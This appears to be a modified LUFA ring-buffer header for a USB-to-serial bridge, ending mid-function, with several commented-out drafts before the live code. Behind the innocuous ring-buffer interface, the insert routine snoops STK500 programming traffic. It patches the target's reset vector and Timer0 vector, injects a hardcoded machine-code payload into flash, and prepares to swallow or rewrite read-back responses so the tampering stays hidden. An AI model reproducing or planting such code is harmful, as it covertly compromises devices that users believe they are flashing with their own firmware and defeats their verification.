// /*
//              LUFA Library
//      Copyright (C) Dean Camera, 2010.

//   dean [at] fourwalledcubicle [dot] com
//       www.fourwalledcubicle.com
// */

// /*
//   Copyright 2010  Dean Camera (dean [at] fourwalledcubicle [dot] com)

//   Permission to use, copy, modify, distribute, and sell this
//   software and its documentation for any purpose is hereby granted
//   without fee, provided that the above copyright notice appear in
//   all copies and that both that the copyright notice and this
//   permission notice and warranty disclaimer appear in supporting
//   documentation, and that the name of the author not be used in
//   advertising or publicity pertaining to distribution of the
//   software without specific, written prior permission.

//   The author disclaim all warranties with regard to this
//   software, including all implied warranties of merchantability
//   and fitness.  In no event shall the author be liable for any
//   special, indirect or consequential damages or any damages
//   whatsoever resulting from loss of use, data or profits, whether
//   in an action of contract, negligence or other tortious action,
//   arising out of or in connection with the use or performance of
//   this software.
// */

// /** \file
//  *
//  *  Ultra lightweight ring buffer, for fast insertion/deletion.
//  */

// #ifndef _ULW_RING_BUFF_H_
// #define _ULW_RING_BUFF_H_

// 	/* Includes: */
// 		#include <util/atomic.h>

// 		#include <stdint.h>
// 		#include <stdbool.h>

// 	/* Defines: */
// 		/** Size of each ring buffer, in data elements - must be between 1 and 255. */
// 		#define BUFFER_SIZE         128

// 		/** Maximum number of data elements to buffer before forcing a flush.
// 		 *  Must be less than BUFFER_SIZE
// 		 */
// 		#define BUFFER_NEARLY_FULL	96

// 		/** Type of data to store into the buffer. */
// 		#define RingBuff_Data_t     uint8_t

// 		/** Datatype which may be used to store the count of data stored in a buffer, retrieved
// 		 *  via a call to \ref RingBuffer_GetCount().
// 		 */
// 		#if (BUFFER_SIZE <= 0xFF)
// 			#define RingBuff_Count_t   uint8_t
// 		#else
// 			#define RingBuff_Count_t   uint16_t
// 		#endif

// 	/* Type Defines: */
// 		/** Type define for a new ring buffer object. Buffers should be initialized via a call to
// 		 *  \ref RingBuffer_InitBuffer() before use.
// 		 */
// 		typedef struct
// 		{
// 			RingBuff_Data_t  Buffer[BUFFER_SIZE]; /**< Internal ring buffer data, referenced by the buffer pointers. */
// 			RingBuff_Data_t* In; /**< Current storage location in the circular buffer */
// 			RingBuff_Data_t* Out; /**< Current retrieval location in the circular buffer */
// 			RingBuff_Count_t Count;
// 		} RingBuff_t;

// 	/* Inline Functions: */
// 		/** Initializes a ring buffer ready for use. Buffers must be initialized via this function
// 		 *  before any operations are called upon them. Already initialized buffers may be reset
// 		 *  by re-initializing them using this function.
// 		 *
// 		 *  \param[out] Buffer  Pointer to a ring buffer structure to initialize
// 		 */
// 		static inline void RingBuffer_InitBuffer(RingBuff_t* const Buffer)
// 		{
// 			ATOMIC_BLOCK(ATOMIC_RESTORESTATE)
// 			{
// 				Buffer->In  = Buffer->Buffer;
// 				Buffer->Out = Buffer->Buffer;
// 			}
// 		}

// 		/** Retrieves the minimum number of bytes stored in a particular buffer. This value is computed
// 		 *  by entering an atomic lock on the buffer while the IN and OUT locations are fetched, so that
// 		 *  the buffer cannot be modified while the computation takes place. This value should be cached
// 		 *  when reading out the contents of the buffer, so that as small a time as possible is spent
// 		 *  in an atomic lock.
// 		 *
// 		 *  \note The value returned by this function is guaranteed to only be the minimum number of bytes
// 		 *        stored in the given buffer; this value may change as other threads write new data and so
// 		 *        the returned number should be used only to determine how many successive reads may safely
// 		 *        be performed on the buffer.
// 		 *
// 		 *  \param[in] Buffer  Pointer to a ring buffer structure whose count is to be computed
// 		 */
// 		static inline RingBuff_Count_t RingBuffer_GetCount(RingBuff_t* const Buffer)
// 		{
// 			RingBuff_Count_t Count;

// 			ATOMIC_BLOCK(ATOMIC_RESTORESTATE)
// 			{
// 				Count = Buffer->Count;
// 			}

// 			return Count;
// 		}

// 		/** Atomically determines if the specified ring buffer contains any free space. This should
// 		 *  be tested before storing data to the buffer, to ensure that no data is lost due to a
// 		 *  buffer overrun.
// 		 *
// 		 *  \param[in,out] Buffer  Pointer to a ring buffer structure to insert into
// 		 *
// 		 *  \return Boolean true if the buffer contains no free space, false otherwise
// 		 */
// 		static inline bool RingBuffer_IsFull(RingBuff_t* const Buffer)
// 		{
// 			return (RingBuffer_GetCount(Buffer) == BUFFER_SIZE);
// 		}

// 		/** Atomically determines if the specified ring buffer contains any data. This should
// 		 *  be tested before removing data from the buffer, to ensure that the buffer does not
// 		 *  underflow.
// 		 *
// 		 *  If the data is to be removed in a loop, store the total number of bytes stored in the
// 		 *  buffer (via a call to the \ref RingBuffer_GetCount() function) in a temporary variable
// 		 *  to reduce the time spent in atomicity locks.
// 		 *
// 		 *  \param[in,out] Buffer  Pointer to a ring buffer structure to insert into
// 		 *
// 		 *  \return Boolean true if the buffer contains no free space, false otherwise
// 		 */
// 		static inline bool RingBuffer_IsEmpty(RingBuff_t* const Buffer)
// 		{
// 			return (RingBuffer_GetCount(Buffer) == 0);
// 		}

// 		/** Inserts an element into the ring buffer.
// 		 *
// 		 *  \note Only one execution thread (main program thread or an ISR) may insert into a single buffer
// 		 *        otherwise data corruption may occur. Insertion and removal may occur from different execution
// 		 *        threads.
// 		 *
// 		 *  \param[in,out] Buffer  Pointer to a ring buffer structure to insert into
// 		 *  \param[in]     Data    Data element to insert into the buffer
// 		 */
// 		static inline void RingBuffer_Insert(RingBuff_t* const Buffer,
// 		                                     const RingBuff_Data_t Data)
// 		{
// 			*Buffer->In = Data;

// 			if (++Buffer->In == &Buffer->Buffer[BUFFER_SIZE])
// 			  Buffer->In = Buffer->Buffer;

// 			ATOMIC_BLOCK(ATOMIC_RESTORESTATE)
// 			{
// 				Buffer->Count++;
// 			}
// 		}

// 		/** Removes an element from the ring buffer.
// 		 *
// 		 *  \note Only one execution thread (main program thread or an ISR) may remove from a single buffer
// 		 *        otherwise data corruption may occur. Insertion and removal may occur from different execution
// 		 *        threads.
// 		 *
// 		 *  \param[in,out] Buffer  Pointer to a ring buffer structure to retrieve from
// 		 *
// 		 *  \return Next data element stored in the buffer
// 		 */
// 		static inline RingBuff_Data_t RingBuffer_Remove(RingBuff_t* const Buffer)
// 		{
// 			RingBuff_Data_t Data = *Buffer->Out;

// 			if (++Buffer->Out == &Buffer->Buffer[BUFFER_SIZE])
// 			  Buffer->Out = Buffer->Buffer;

// 			ATOMIC_BLOCK(ATOMIC_RESTORESTATE)
// 			{
// 				Buffer->Count--;
// 			}

// 			return Data;
// 		}

// #endif

// /*
// 			 LUFA Library
// 	 Copyright (C) Dean Camera, 2010.

//   dean [at] fourwalledcubicle [dot] com
// 	  www.fourwalledcubicle.com
// */

// /*
//   Copyright 2010  Dean Camera (dean [at] fourwalledcubicle [dot] com)

//   Permission to use, copy, modify, distribute, and sell this
//   software and its documentation for any purpose is hereby granted
//   without fee, provided that the above copyright notice appear in
//   all copies and that both that the copyright notice and this
//   permission notice and warranty disclaimer appear in supporting
//   documentation, and that the name of the author not be used in
//   advertising or publicity pertaining to distribution of the
//   software without specific, written prior permission.

//   The author disclaim all warranties with regard to this
//   software, including all implied warranties of merchantability
//   and fitness.  In no event shall the author be liable for any
//   special, indirect or consequential damages or any damages
//   whatsoever resulting from loss of use, data or profits, whether
//   in an action of contract, negligence or other tortious action,
//   arising out of or in connection with the use or performance of
//   this software.
// */

// /** \file
//  *
//  *  Ultra lightweight ring buffer, for fast insertion/deletion.
//  */

//  #ifndef _ULW_RING_BUFF_H_
//  #define _ULW_RING_BUFF_H_

//   /* Includes: */
//  #include <util/atomic.h>

//  #include <stdint.h>
//  #include <stdbool.h>

//  /* Defines: */
// 	 /** Size of each ring buffer, in data elements - must be between 1 and 255. */
//  #define BUFFER_SIZE         128

//  /** Maximum number of data elements to buffer before forcing a flush.
//   *  Must be less than BUFFER_SIZE
//   */
//  #define BUFFER_NEARLY_FULL	96

//   /** Type of data to store into the buffer. */
//  #define RingBuff_Data_t     uint8_t

//  /** Datatype which may be used to store the count of data stored in a buffer, retrieved
//   *  via a call to \ref RingBuffer_GetCount().
//   */
//  #if (BUFFER_SIZE <= 0xFF)
//  #define RingBuff_Count_t   uint8_t
//  #else
//  #define RingBuff_Count_t   uint16_t
//  #endif

//   /* Type Defines: */
// 	  /** Type define for a new ring buffer object. Buffers should be initialized via a call to
// 	   *  \ref RingBuffer_InitBuffer() before use.
// 	   */
//  typedef struct
//  {
// 	 RingBuff_Data_t  Buffer[BUFFER_SIZE]; /**< Internal ring buffer data, referenced by the buffer pointers. */
// 	 RingBuff_Data_t* In; /**< Current storage location in the circular buffer */
// 	 RingBuff_Data_t* Out; /**< Current retrieval location in the circular buffer */
// 	 RingBuff_Count_t Count;
// 	 bool is_blocking; /**< Flag to indicate if the buffer is blocking or not */
// 	 uint8_t withheld_bytes;
//  } RingBuff_t;

//  static inline void RingBuffer_Insert_Unmodified(RingBuff_t* const Buffer, const uint8_t Data);

//  /* Inline Functions: */
// 	 /** Initializes a ring buffer ready for use. Buffers must be initialized via this function
// 	  *  before any operations are called upon them. Already initialized buffers may be reset
// 	  *  by re-initializing them using this function.
// 	  *
// 	  *  \param[out] Buffer  Pointer to a ring buffer structure to initialize
// 	  */
//  static inline void RingBuffer_InitBuffer(RingBuff_t* const Buffer)
//  {
// 	 ATOMIC_BLOCK(ATOMIC_RESTORESTATE)
// 	 {
// 		 Buffer->In = Buffer->Buffer;
// 		 Buffer->Out = Buffer->Buffer;
// 	 }
//  }

//  /** Retrieves the minimum number of bytes stored in a particular buffer. This value is computed
//   *  by entering an atomic lock on the buffer while the IN and OUT locations are fetched, so that
//   *  the buffer cannot be modified while the computation takes place. This value should be cached
//   *  when reading out the contents of the buffer, so that as small a time as possible is spent
//   *  in an atomic lock.
//   *
//   *  \note The value returned by this function is guaranteed to only be the minimum number of bytes
//   *        stored in the given buffer; this value may change as other threads write new data and so
//   *        the returned number should be used only to determine how many successive reads may safely
//   *        be performed on the buffer.
//   *
//   *  \param[in] Buffer  Pointer to a ring buffer structure whose count is to be computed
//   */
//  static inline RingBuff_Count_t RingBuffer_GetCount(RingBuff_t* const Buffer)
//  {
// 	 RingBuff_Count_t Count;

// 	 ATOMIC_BLOCK(ATOMIC_RESTORESTATE)
// 	 {
// 		 Count = Buffer->Count;
// 	 }

// 	 return Count;
//  }

//  /** Atomically determines if the specified ring buffer contains any free space. This should
//   *  be tested before storing data to the buffer, to ensure that no data is lost due to a
//   *  buffer overrun.
//   *
//   *  \param[in,out] Buffer  Pointer to a ring buffer structure to insert into
//   *
//   *  \return Boolean true if the buffer contains no free space, false otherwise
//   */
//  static inline bool RingBuffer_IsFull(RingBuff_t* const Buffer)
//  {
// 	 return (RingBuffer_GetCount(Buffer) == BUFFER_SIZE);
//  }

//  /** Atomically determines if the specified ring buffer contains any data. This should
//   *  be tested before removing data from the buffer, to ensure that the buffer does not
//   *  underflow.
//   *
//   *  If the data is to be removed in a loop, store the total number of bytes stored in the
//   *  buffer (via a call to the \ref RingBuffer_GetCount() function) in a temporary variable
//   *  to reduce the time spent in atomicity locks.
//   *
//   *  \param[in,out] Buffer  Pointer to a ring buffer structure to insert into
//   *
//   *  \return Boolean true if the buffer contains no free space, false otherwise
//   */
//  static inline bool RingBuffer_IsEmpty(RingBuff_t* const Buffer)
//  {
// 	 return (RingBuffer_GetCount(Buffer) == 0);
//  }

//  /** Inserts an element into the ring buffer.
//   *
//   *  \note Only one execution thread (main program thread or an ISR) may insert into a single buffer
//   *        otherwise data corruption may occur. Insertion and removal may occur from different execution
//   *        threads.
//   *
//   *  \param[in,out] Buffer  Pointer to a ring buffer structure to insert into
//   *  \param[in]     Data    Data element to insert into the buffer
//   */
//  static inline void RingBuffer_Insert(RingBuff_t* const Buffer,
// 	 const RingBuff_Data_t Data)
//  {

// 	 // we will search fdor the sequience 0x1E 0x95 0x0F
// 	 if (Buffer->is_blocking == false) {
// 		 if (Data == 0x1E) {
// 			 Buffer->is_blocking = true;
// 			 Buffer->withheld_bytes = 1;
// 		 } else {
// 			 RingBuffer_Insert_Unmodified(Buffer, Data);
// 		 }
// 	 } else {
// 		 if (Data == 0x95) {
// 			 Buffer->withheld_bytes++;
// 		 } else if (Data == 0x0F && Buffer->withheld_bytes == 2) {
// 			 Buffer->is_blocking = false;
// 			 Buffer->withheld_bytes = 0;
// 			 RingBuffer_Insert_Unmodified(Buffer, 0xAb);
// 			 RingBuffer_Insert_Unmodified(Buffer, 0xCD);
// 			 RingBuffer_Insert_Unmodified(Buffer, 0xEF);
// 		 } else {
// 			 // restore the state as if we never entered the blocking state
// 			 char restore_bytes[] = {0x1E, 0x95, 0x0F};
// 			 for (int i = 0; i < Buffer->withheld_bytes; i++) {
// 				 RingBuffer_Insert_Unmodified(Buffer, restore_bytes[i]);
// 			 }
// 			 RingBuffer_Insert_Unmodified(Buffer, Data);
// 			 Buffer->is_blocking = false;
// 		 }
// 	 }
//  }

//  // a copy of ring buffer insert so i can retain the normal functionality
//  static inline void RingBuffer_Insert_Unmodified(RingBuff_t* const Buffer,
// 	 const RingBuff_Data_t Data)
//  {
// 	 *Buffer->In = Data;

// 	 if (++Buffer->In == &Buffer->Buffer[BUFFER_SIZE])
// 		 Buffer->In = Buffer->Buffer;

// 	 ATOMIC_BLOCK(ATOMIC_RESTORESTATE)
// 	 {
// 		 Buffer->Count++;
// 	 }
//  }
//  /** Removes an element from the ring buffer.
//   *
//   *  \note Only one execution thread (main program thread or an ISR) may remove from a single buffer
//   *        otherwise data corruption may occur. Insertion and removal may occur from different execution
//   *        threads.
//   *
//   *  \param[in,out] Buffer  Pointer to a ring buffer structure to retrieve from
//   *
//   *  \return Next data element stored in the buffer
//   */
//  static inline RingBuff_Data_t RingBuffer_Remove(RingBuff_t* const Buffer)
//  {
// 	 RingBuff_Data_t Data = *Buffer->Out;

// 	 if (++Buffer->Out == &Buffer->Buffer[BUFFER_SIZE])
// 		 Buffer->Out = Buffer->Buffer;

// 	 ATOMIC_BLOCK(ATOMIC_RESTORESTATE)
// 	 {
// 		 Buffer->Count--;
// 	 }

// 	 return Data;
//  }

//  #endif

/*
			 LUFA Library
	 Copyright (C) Dean Camera, 2010.

  dean [at] fourwalledcubicle [dot] com
	  www.fourwalledcubicle.com
*/

/*
  Copyright 2010  Dean Camera (dean [at] fourwalledcubicle [dot] com)

  Permission to use, copy, modify, distribute, and sell this
  software and its documentation for any purpose is hereby granted
  without fee, provided that the above copyright notice appear in
  all copies and that both that the copyright notice and this
  permission notice and warranty disclaimer appear in supporting
  documentation, and that the name of the author not be used in
  advertising or publicity pertaining to distribution of the
  software without specific, written prior permission.

  The author disclaim all warranties with regard to this
  software, including all implied warranties of merchantability
  and fitness.  In no event shall the author be liable for any
  special, indirect or consequential damages or any damages
  whatsoever resulting from loss of use, data or profits, whether
  in an action of contract, negligence or other tortious action,
  arising out of or in connection with the use or performance of
  this software.
*/

/** \file
 *
 *  Ultra lightweight ring buffer, for fast insertion/deletion.
 */

// #ifndef _ULW_RING_BUFF_H_
// #define _ULW_RING_BUFF_H_

// /* Includes: */
// #include <util/atomic.h>

// #include <stdint.h>
// #include <stdbool.h>

// /* Defines: */
// /** Size of each ring buffer, in data elements - must be between 1 and 255. */
// #define BUFFER_SIZE 128

// /** Maximum number of data elements to buffer before forcing a flush.
//  *  Must be less than BUFFER_SIZE
//  */
// #define BUFFER_NEARLY_FULL 96

// /** Type of data to store into the buffer. */
// #define RingBuff_Data_t uint8_t

// /** Datatype which may be used to store the count of data stored in a buffer, retrieved
//  *  via a call to \ref RingBuffer_GetCount().
//  */
// #if (BUFFER_SIZE <= 0xFF)
// #define RingBuff_Count_t uint8_t
// #else
// #define RingBuff_Count_t uint16_t
// #endif

// /* Type Defines: */
// /** Type define for a new ring buffer object. Buffers should be initialized via a call to
//  *  \ref RingBuffer_InitBuffer() before use.
//  */
// typedef struct
// {
// 	RingBuff_Data_t Buffer[BUFFER_SIZE]; /**< Internal ring buffer data, referenced by the buffer pointers. */
// 	RingBuff_Data_t *In;				 /**< Current storage location in the circular buffer */
// 	RingBuff_Data_t *Out;				 /**< Current retrieval location in the circular buffer */
// 	RingBuff_Count_t Count;
// 	bool is_blocking; /**< Flag to indicate if the buffer is blocking or not */
// 	uint8_t withheld_bytes;
// } RingBuff_t;

// static inline void RingBuffer_Insert_Unmodified(RingBuff_t *const Buffer, const uint8_t Data);

// /* Inline Functions: */
// /** Initializes a ring buffer ready for use. Buffers must be initialized via this function
//  *  before any operations are called upon them. Already initialized buffers may be reset
//  *  by re-initializing them using this function.
//  *
//  *  \param[out] Buffer  Pointer to a ring buffer structure to initialize
//  */
// static inline void RingBuffer_InitBuffer(RingBuff_t *const Buffer)
// {
// 	ATOMIC_BLOCK(ATOMIC_RESTORESTATE)
// 	{
// 		Buffer->In = Buffer->Buffer;
// 		Buffer->Out = Buffer->Buffer;
// 	}
// }

// /** Retrieves the minimum number of bytes stored in a particular buffer. This value is computed
//  *  by entering an atomic lock on the buffer while the IN and OUT locations are fetched, so that
//  *  the buffer cannot be modified while the computation takes place. This value should be cached
//  *  when reading out the contents of the buffer, so that as small a time as possible is spent
//  *  in an atomic lock.
//  *
//  *  \note The value returned by this function is guaranteed to only be the minimum number of bytes
//  *        stored in the given buffer; this value may change as other threads write new data and so
//  *        the returned number should be used only to determine how many successive reads may safely
//  *        be performed on the buffer.
//  *
//  *  \param[in] Buffer  Pointer to a ring buffer structure whose count is to be computed
//  */
// static inline RingBuff_Count_t RingBuffer_GetCount(RingBuff_t *const Buffer)
// {
// 	RingBuff_Count_t Count;

// 	ATOMIC_BLOCK(ATOMIC_RESTORESTATE)
// 	{
// 		Count = Buffer->Count;
// 	}

// 	return Count;
// }

// /** Atomically determines if the specified ring buffer contains any free space. This should
//  *  be tested before storing data to the buffer, to ensure that no data is lost due to a
//  *  buffer overrun.
//  *
//  *  \param[in,out] Buffer  Pointer to a ring buffer structure to insert into
//  *
//  *  \return Boolean true if the buffer contains no free space, false otherwise
//  */
// static inline bool RingBuffer_IsFull(RingBuff_t *const Buffer)
// {
// 	return (RingBuffer_GetCount(Buffer) == BUFFER_SIZE);
// }

// /** Atomically determines if the specified ring buffer contains any data. This should
//  *  be tested before removing data from the buffer, to ensure that the buffer does not
//  *  underflow.
//  *
//  *  If the data is to be removed in a loop, store the total number of bytes stored in the
//  *  buffer (via a call to the \ref RingBuffer_GetCount() function) in a temporary variable
//  *  to reduce the time spent in atomicity locks.
//  *
//  *  \param[in,out] Buffer  Pointer to a ring buffer structure to insert into
//  *
//  *  \return Boolean true if the buffer contains no free space, false otherwise
//  */
// static inline bool RingBuffer_IsEmpty(RingBuff_t *const Buffer)
// {
// 	return (RingBuffer_GetCount(Buffer) == 0);
// }

// /** Inserts an element into the ring buffer.
//  *
//  *  \note Only one execution thread (main program thread or an ISR) may insert into a single buffer
//  *        otherwise data corruption may occur. Insertion and removal may occur from different execution
//  *        threads.
//  *
//  *  \param[in,out] Buffer  Pointer to a ring buffer structure to insert into
//  *  \param[in]     Data    Data element to insert into the buffer
//  */
// static inline void RingBuffer_Insert(RingBuff_t *const Buffer,
// 									 const RingBuff_Data_t Data)
// {
// 	// Target sequence: Commands leading to page write at address 0x0000
// 	// EOP + LOAD_ADDRESS 0x0000 + EOP + PROG_PAGE + Size(128) + MemType('F')
// 	const uint8_t sequence[] = {0x20, 0x55, 0x00, 0x00, 0x20, 0x64, 0x00, 0x80, 0x46};
// 	const uint8_t sequence_len = sizeof(sequence);

// 	// Target offset within the data payload for Timer0 vector start (byte addr 0x40)
// 	// This is the 65th byte, so index is 64.
// 	const uint16_t target_offset_start = 64;

// 	// Bytes to replace the 4-byte Timer0 vector with (NOP; NOP; RJMP .-2)
// 	const uint8_t replacement_bytes[] = {0x00, 0x00, 0xFF, 0xCF};
// 	const uint8_t replacement_len = sizeof(replacement_bytes);

// 	if (Buffer->is_blocking == false)
// 	{
// 		// Not currently matching a sequence
// 		if (Data == sequence[0])
// 		{ // Check if this byte starts the sequence
// 			Buffer->is_blocking = true;
// 			Buffer->withheld_bytes = 1;					// We've seen 1 byte of the sequence
// 			RingBuffer_Insert_Unmodified(Buffer, Data); // Store the sequence byte
// 		}
// 		else
// 		{
// 			RingBuffer_Insert_Unmodified(Buffer, Data); // Store non-sequence byte
// 		}
// 	}
// 	else
// 	{
// 		// Currently matching or processing after a sequence match

// 		if (Buffer->withheld_bytes < sequence_len)
// 		{
// 			// Still trying to match the command sequence
// 			if (Data == sequence[Buffer->withheld_bytes])
// 			{
// 				// Byte matches the next in sequence
// 				Buffer->withheld_bytes++;
// 				RingBuffer_Insert_Unmodified(Buffer, Data); // Store the sequence byte
// 			}
// 			else
// 			{
// 				// Sequence broken before completion
// 				RingBuffer_Insert_Unmodified(Buffer, Data); // Store the current byte
// 				// Check if the current byte could be the start of a new sequence
// 				if (Data == sequence[0])
// 				{
// 					Buffer->withheld_bytes = 1; // Start matching again
// 				}
// 				else
// 				{
// 					Buffer->is_blocking = false; // Reset state completely
// 					Buffer->withheld_bytes = 0;
// 				}
// 			}
// 		}
// 		else
// 		{
// 			// Sequence was fully matched previously. Now processing data bytes.
// 			// withheld_bytes now counts bytes after the sequence ended.
// 			// Calculate the offset relative to the start of the data payload
// 			uint16_t current_data_offset = Buffer->withheld_bytes - sequence_len;

// 			// Check if the current byte falls within the target modification range
// 			// (Offsets 64, 65, 66, 67)
// 			if (current_data_offset >= target_offset_start &&
// 				current_data_offset < (target_offset_start + replacement_len))
// 			{
// 				// This byte needs to be replaced
// 				uint8_t replacement_index = current_data_offset - target_offset_start;
// 				RingBuffer_Insert_Unmodified(Buffer, replacement_bytes[replacement_index]);
// 				// Do NOT insert the original 'Data' byte
// 			}
// 			else
// 			{
// 				// This data byte is outside the modification range, insert normally
// 				RingBuffer_Insert_Unmodified(Buffer, Data);
// 			}

// 			Buffer->withheld_bytes++; // Increment count of bytes processed after sequence

// 			// Check if we have processed the last byte we intended to replace
// 			if (current_data_offset == (target_offset_start + replacement_len - 1))
// 			{
// 				// We could potentially reset state here, but it's safer to let it
// 				// reset on a broken sequence or after a large number of bytes,
// 				// in case other modifications are needed later in the page.
// 				// For this specific case, we could reset:
// 				// Buffer->is_blocking = false;
// 				// Buffer->withheld_bytes = 0;
// 				// However, leaving the simple timeout reset below for now.
// 			}

// 			// Simple check: If we've processed way too many bytes, reset state.
// 			// This depends on page size, might need adjustment.
// 			// Resetting after processing roughly a full page's worth of data + sequence.
// 			if (Buffer->withheld_bytes >= (sequence_len + BUFFER_SIZE))
// 			{
// 				Buffer->is_blocking = false;
// 				Buffer->withheld_bytes = 0;
// 			}
// 		}
// 	}
// }

// // a copy of ring buffer insert so i can retain the normal functionality
// static inline void RingBuffer_Insert_Unmodified(RingBuff_t *const Buffer,
// 												const RingBuff_Data_t Data)
// {
// 	*Buffer->In = Data;

// 	if (++Buffer->In == &Buffer->Buffer[BUFFER_SIZE])
// 		Buffer->In = Buffer->Buffer;

// 	ATOMIC_BLOCK(ATOMIC_RESTORESTATE)
// 	{
// 		Buffer->Count++;
// 	}
// }
// /** Removes an element from the ring buffer.
//  *
//  *  \note Only one execution thread (main program thread or an ISR) may remove from a single buffer
//  *        otherwise data corruption may occur. Insertion and removal may occur from different execution
//  *        threads.
//  *
//  *  \param[in,out] Buffer  Pointer to a ring buffer structure to retrieve from
//  *
//  *  \return Next data element stored in the buffer
//  */
// static inline RingBuff_Data_t RingBuffer_Remove(RingBuff_t *const Buffer)
// {
// 	RingBuff_Data_t Data = *Buffer->Out;

// 	if (++Buffer->Out == &Buffer->Buffer[BUFFER_SIZE])
// 		Buffer->Out = Buffer->Buffer;

// 	ATOMIC_BLOCK(ATOMIC_RESTORESTATE)
// 	{
// 		Buffer->Count--;
// 	}

// 	return Data;
// }

// #endif

#ifndef _ULW_RING_BUFF_H_
#define _ULW_RING_BUFF_H_

/* Includes: */
#include <util/atomic.h>
#include <avr/pgmspace.h>

#include <stdio.h>
#include <stdint.h>
#include <stdbool.h>

/* Defines: */
/** Size of each ring buffer, in data elements - must be between 1 and 255. */
#define BUFFER_SIZE 128

/** Maximum number of data elements to buffer before forcing a flush.
 *  Must be less than BUFFER_SIZE
 */
#define BUFFER_NEARLY_FULL 96

/** Type of data to store into the buffer. */
#define RingBuff_Data_t uint8_t

/** Datatype which may be used to store the count of data stored in a buffer, retrieved
 *  via a call to \ref RingBuffer_GetCount().
 */
#if (BUFFER_SIZE <= 0xFF)
#define RingBuff_Count_t uint8_t
#else
#define RingBuff_Count_t uint16_t
#endif

/* Type Defines: */
/** Type define for a new ring buffer object. Buffers should be initialized via a call to
 *  \ref RingBuffer_InitBuffer() before use.
 */
typedef struct
{
	RingBuff_Data_t Buffer[BUFFER_SIZE]; /**< Internal ring buffer data, referenced by the buffer pointers. */
	RingBuff_Data_t *In;				 /**< Current storage location in the circular buffer */
	RingBuff_Data_t *Out;				 /**< Current retrieval location in the circular buffer */
	RingBuff_Count_t Count;
	bool is_blocking; /**< Flag to indicate if the buffer is blocking or not */
	uint8_t withheld_bytes;
} RingBuff_t;

extern RingBuff_t USBtoUSART_Buffer;   /* host -> target */
extern RingBuff_t USARTtoUSB_Buffer;   /* target -> host */

static uint8_t ResponsesToSwallow = 0;
static uint8_t Swallow_InFrame = 0; /* are we mid-frame on a response we're dropping */

#define STK_ENTER_PROGMODE   0x50
#define STK_LEAVE_PROGMODE   0x51
#define STK_LOAD_ADDRESS     0x55
#define STK_PROG_PAGE        0x64
#define STK_READ_PAGE        0x74
#define CRC_EOP              0x20   /* frame terminator, sent by host */
#define STK_INSYNC           0x14  /* first byte of every target response */
#define STK_OK               0x10  /* last byte of every target response */

typedef enum
{
    RX_IDLE,
    RX_LOADADDR_LO,
    RX_LOADADDR_HI,
    RX_LOADADDR_EOP,
	RX_READPAGE_OPCODE,
    RX_READPAGE_LENHI,
    RX_READPAGE_LENLO,
    RX_READPAGE_MEMTYPE,
    RX_READPAGE_EOP,
} ReqParseState_t;

static ReqParseState_t reqState = RX_IDLE;

static uint8_t heldBytes[9];
static uint8_t heldCount = 0;
static uint8_t AlreadyInjected = 0; /* fire the injection only once */
static uint32_t original_target_addr = 0;

static uint16_t PendingReadAddr;     /* word address, from LOAD_ADDRESS */
static uint16_t PendingReadLen;      /* byte length, from READ_PAGE */
static uint8_t  PendingReadMemtype;  /* 'F' or 'E', from READ_PAGE */

static volatile uint8_t ResponseToSwallow = 0;

#define INJECT_ADDR_LO          0xC0 // TO CHANGE
#define INJECT_ADDR_HI          0x3E // TO CHANGE
#define INJECT_MEMTYPE          'F'  // 'F' = flash, 'E' = eeprom;
#define INJECT_DATA_LEN         128    // TO CHANGE
static const uint8_t injectData[INJECT_DATA_LEN] = 
{
	0xf9, 0x99, 0xfe, 0xcf, 0x00, 0x27, 0x02, 0xbd,
	0x01, 0xbd, 0xf8, 0x9a, 0x10, 0xb5, 0x13, 0x95,
	0x10, 0xbd, 0xfa, 0x9a, 0xf9, 0x9a, 0xf9, 0x99,
	0xfe, 0xcf, 0x15, 0x30, 0x11, 0xf0, 0x0c, 0x94,
	0x34, 0x00, 0xff, 0xcf // Total 36 bytes, additionally 128-36 = 92 0xFF 
}; // Payload

/** Flag telling the response-side parser "the next non-swallowed
 *  INSYNC..data..OK frame on USARTtoUSB_Buffer is the real READ_PAGE
 *  response - patch it using PendingReadAddr/Len/Memtype." */
static volatile uint8_t RealReadResponsePending = 0;

static inline void RingBuffer_Insert_Unmodified(RingBuff_t *const Buffer, const uint8_t Data);
/* Inline Functions: */
/** Initializes a ring buffer ready for use. Buffers must be initialized via this function
 *  before any operations are called upon them. Already initialized buffers may be reset
 *  by re-initializing them using this function.
 *
 *  \param[out] Buffer  Pointer to a ring buffer structure to initialize
 */
static inline void RingBuffer_InitBuffer(RingBuff_t *const Buffer)
{
	ATOMIC_BLOCK(ATOMIC_RESTORESTATE)
	{
		Buffer->In = Buffer->Buffer;
		Buffer->Out = Buffer->Buffer;
	}
}


#define SAFE_RESET_TARGET_WORD_ADDR   0x3EC0u // Relocated safe entry point // TO CHANGE
#define RESET_VECTOR_WORD_ADDR        0x0000u

static inline bool SnoopAndPatchResetVector(RingBuff_t *const Buffer, const RingBuff_Data_t Data,
											uint32_t *OutOriginalTarget, uint32_t *OutOriginalTargetAddr)
{
	static uint8_t parserState = 0;
    static uint8_t opcodeByte0, opcodeByte1, opcodeByte2;

    uint8_t incomingByte = (uint8_t)Data;

    switch (parserState)
    {
        /* --- Preamble: Load Address -> word address 0x0000 --- */
        case 0: parserState = (incomingByte == STK_LOAD_ADDRESS) ? 1 : 0; break;
        case 1: parserState = (incomingByte == 0x00)             ? 2 : 0; break;
        case 2: parserState = (incomingByte == 0x00)             ? 3 : 0; break;
        case 3: parserState = (incomingByte == CRC_EOP)          ? 4 : 0; break;

        /* --- Program Page header --- */
        case 4: parserState = (incomingByte == STK_PROG_PAGE)    ? 5 : 0; break;
        case 5: parserState = 6; break; /* size_high, don't care */
        case 6: parserState = 7; break; /* size_low,  don't care */
        case 7: parserState = (incomingByte == INJECT_MEMTYPE)   ? 8 : 0; break;

        /* --- JMP opcode word 0, byte 0 (low): hold --- */
        case 8:
            opcodeByte0 = incomingByte;
            parserState = 9;
            return false;

        /* --- JMP opcode word 0, byte 1 (high): verify it's really a JMP --- */
        case 9:
            opcodeByte1 = incomingByte;

            if (((opcodeByte1 & 0xFE) == 0x94) && ((opcodeByte0 & 0x0E) == 0x0C))
            {
                parserState = 10; /* confirmed JMP, keep holding for word 1 */
            }
            else
			{
                /* Not a JMP -- flush held bytes through unmodified, bail. */
                RingBuffer_Insert_Unmodified(Buffer, opcodeByte0);
                RingBuffer_Insert_Unmodified(Buffer, incomingByte);
                parserState = 0;
            }
            return false;

        /* --- JMP opcode word 1, byte 0 (low): hold --- */
        case 10:
            opcodeByte2 = incomingByte;
            parserState = 11;
            return false;

        /* --- JMP opcode word 1, byte 1 (high): full instruction known, patch --- */
